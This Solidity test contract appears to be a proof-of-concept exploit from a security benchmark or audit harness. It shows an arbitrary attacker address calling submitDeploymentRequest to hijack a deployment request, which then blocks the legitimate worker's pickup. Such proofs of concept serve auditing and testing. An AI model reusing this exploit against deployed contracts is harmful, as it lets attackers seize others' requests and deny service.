// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_446_L08_r1 is ExhibitHarness {
    function _createIssuedRequest(bytes32 pid) private returns (bytes32 requestID) {
        requestID = blueprint.createProjectIDAndDeploymentRequest(
            pid,
            "base64Proposal",
            "https://server.example"
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid1 = bytes32(uint256(0x1111));
        bytes32 pid2 = bytes32(uint256(0x2222));

        bytes32 req1 = _createIssuedRequest(pid1);
        bytes32 req2 = _createIssuedRequest(pid2);

        bytes memory data2 = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector,
            pid2,
            req2
        );

        vm.prank(workerAddress);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), data2);
        assertTrue(okBefore, "legitimate worker pickup should succeed before attack");

        bytes memory data1 = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector,
            pid1,
            req1
        );

        vm.prank(attacker);
        (bool attackOk,) = address(blueprint).call(data1);
        assertTrue(attackOk, "attacker pickup should succeed");

        (BlueprintCore.Status status, address deployWorker) =
            blueprint.requestDeploymentStatus(req1);
        assertEq(uint256(status), uint256(BlueprintCore.Status.Pickup), "request should be picked up");
        assertEq(deployWorker, attacker, "attacker should be recorded as worker");

        vm.prank(workerAddress);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), data1);
        assertFalse(okAfter, "legitimate worker pickup should revert after attacker pickup");
    }
}
